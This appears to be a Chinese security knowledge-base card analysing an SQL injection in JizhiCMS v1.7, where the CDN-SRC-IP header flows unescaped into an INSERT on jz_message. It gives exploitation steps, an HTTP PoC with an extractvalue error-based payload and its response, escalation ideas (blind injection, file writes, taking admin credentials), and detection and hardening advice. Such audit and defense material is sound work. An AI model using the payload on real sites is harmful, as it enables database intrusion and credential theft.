---
id: web-generic-sqli-jizhicms-message-getip-cdn-src-ip-insert
title: 极致CMS 留言 INSERT 注入：GetIP() 盲信 CDN-SRC-IP 头，ip 值未经转义拼进 jz_message INSERT，extractvalue 报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: jizhicms-message-getip-header-insert-sqli
tags:
- php
- cms
- jizhicms
- sqli
- insert
- header-injection
- error-based
- code-audit
cve: []
severity: high
confidence: high
affected_versions: 极致CMS v1.7（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1006
  verified_at: '2026-11-22T04:00:43+08:00'
  notes: 已对照原文与图01/11核对：GetIP 优先取 HTTP_CDN_SRC_IP 无校验、MessageController 将 ip 原样交给 Model::add 的字符串拼接 INSERT；图11 Burp 响应直接回显数据库错误 XPATH syntax error 与 root@localhost，并打印 INSERT INTO jz_message (title,tid,aid,user,ip,body,tel,addtime,isshow) VALUES (... extractvalue ...)，与卡内 source/sink/注入形态及 PHP 5.6.40+nginx 环境描述一致。affected_versions 保留 v1.7（原文审计对象版本，未给修复区间，正确）；无 sources/source_url/文章ID；dedup top 为自身，comment-add id 字段 INSERT 卡注入源不同；dup-scan 无本篇 pair。未验证点：未复跑；卡片 PoC 表格字段值按原文截图整理。
url: /docs/web/generic/sqli/web-generic-sqli-jizhicms-message-getip-cdn-src-ip-insert/
draft: false
kb_aliases:
- 极致CMS 留言 SQL 注入
- CDN-SRC-IP 注入
- GetIP SQL 注入
- jz_message INSERT 注入
- extractvalue 报错注入
---

## 一句话结论

极致CMS v1.7 留言提交时 `$w['ip'] = GetIP()`，而 `GetIP()` 在 `HTTP_CDN_SRC_IP` 存在时直接返回该请求头而不校验；随后 `M('message')->add($w)` 的 `Model::add()` 把每个值用单引号包裹后直接拼接成 `INSERT INTO jz_message (...) VALUES (...)`，没有转义。攻击者在 `CDN-SRC-IP` 头里放入 `2' and extractvalue(...) and '1`，即可让 ip 值闭合字符串完成报错注入（响应直接回显数据库错误与 `user()` 结果）。

## 原理

- **source**：`/FrPHP/common/Functions.php` 的 `GetIP()` 优先取 `$_SERVER['HTTP_CDN_SRC_IP']`（客户端可任意设置），不做 IP 格式校验（同 CMS 的 XSS 卡有详细代码）。
- **controller**：`/Home/c/MessageController.php::index()` 中 `$w['ip'] = GetIP();`；`body/user/tel` 等字段走 `frparam(...,1)`（`htmlspecialchars`+`addslashes`），而 `ip` 在之后直接赋原始值，未经任何过滤。
- **sink**：`/FrPHP/lib/Model.php::add($row)` 对每个非 null 值执行 `$vals[] = '\''.$value.'\'';` 后 `join` 成 `INSERT INTO {$table} ({$col}) VALUES ({$val})`，没有参数化/转义；`ip` 中的单引号直接闭合 SQL 字符串。
- **注入形态**：请求头 `CDN-SRC-IP: 2' and extractvalue(0x0a,concat(0x0a,(select user()))) and '1` 使 SQL 变为
  `VALUES ('1','4','0','1','2' and extractvalue(0x0a,concat(0x0a,(select user()))) and '1', ...)`；
  `extractvalue` 报错信息（XPATH syntax error）随响应返回，原文实测直接回显 `root@localhost`（图 11）。
- **前置条件**：留言功能开启、可提交留言（会员登录/验证码按目标配置）；错误回显开启时用报错注入，关闭时可改时间盲注（`sleep`）或布尔条件。
- **为什么成立**：IP 属于“系统生成”字段，开发者默认它可信，于是既没在前端校验头，也没在模型层转义；HTTP 头是用户输入，信任边界被画错。

## 触发条件

- 目标为极致CMS v1.7（或同款 `GetIP()` 优先取 `CDN-SRC-IP` 且 `Model::add` 字符串拼接的版本）。
- 留言功能开启，攻击者可提交留言（必要时先登录会员/过验证码）。
- 数据库错误信息随响应返回（报错注入），否则需时间/布尔盲注条件。
- 目标表的字段（title/tid/aid/user/ip/body/tel/addtime/isshow 等）与原文版本一致或可据错误信息调整。

## 利用步骤

1. 正常提交一条留言，抓包确认请求路径 `/message/index.html`。
2. 在请求头加入 `CDN-SRC-IP: 2' and extractvalue(0x0a,concat(0x0a,(select user()))) and '1`，表单字段保持正常值提交。
3. 观察响应中的 SQL 错误，确认 `INSERT INTO jz_message (...) VALUES (...)` 中 ip 值被闭合，报错回显 `root@localhost`。
4. 替换 `select user()` 为 `database()`、`version()`、查管理员表/会员表等；或改用 `sleep(5)` 时间盲注、`and 1=1/1=2` 布尔条件。
5. 视权限可进一步结合 `INTO OUTFILE`/写文件或从数据库中取后台凭据（原文未展开）。

## PoC

```http
POST /message/index.html HTTP/1.1
Host: target
Cookie: PHPSESSID=<会话>
Content-Type: application/x-www-form-urlencoded

tid=4&user=1&title=1&tel=13011111111&body=123
```

```text
请求头：
CDN-SRC-IP: 2' and extractvalue(0x0a,concat(0x0a,(select user()))) and '1
```

```text
响应片段（原文图 11）：
错误信息提示：<br/>数据库错误：XPATH syntax error: '
root@localhost
```

说明：原文在 PHP 5.6.40 + nginx 环境实测报错注入成功；本 worker 未复跑。

## 变体与关联

- 变体：同一头还可注入 HTML 造成后台存储型 XSS（见 [[web-generic-xss-jizhicms-message-getip-cdn-src-ip-admin-stored-xss]]）；`X-Forwarded-For` 分支有 IPv4 正则限制，`CDN-SRC-IP` 无限制最适合注入。
- 关联：[[web-generic-sqli-jizhicms-comment-add-id-field-insert]]（同 CMS 另一条 `Model::add` INSERT 注入：comment 的 id 字段未被业务覆盖）；[[web-generic-sqli-jizhicms-frphp-route-raw-param-murl]]（FrPHP 路由参数注入）。
- 边界：留言关闭、错误回显关闭且无法盲注、WAF 拦截头中的引号/函数名、模型层改为参数化后失效。

## 检测与防御

- 检测：请求头 `CDN-SRC-IP` 含单引号、`extractvalue`、`updatexml`、`sleep(`、`select` 等；数据库错误响应中出现 INSERT 语句与 XPATH 语法错误；留言表 ip 字段出现非 IP 字符。
- 防御：`GetIP()` 做 `FILTER_VALIDATE_IP` 校验；模型 `add/update` 全部使用 PDO 预处理参数绑定并对表字段严格白名单；生产关闭详细数据库错误回显；WAF 对可伪造头做 IP 格式校验。
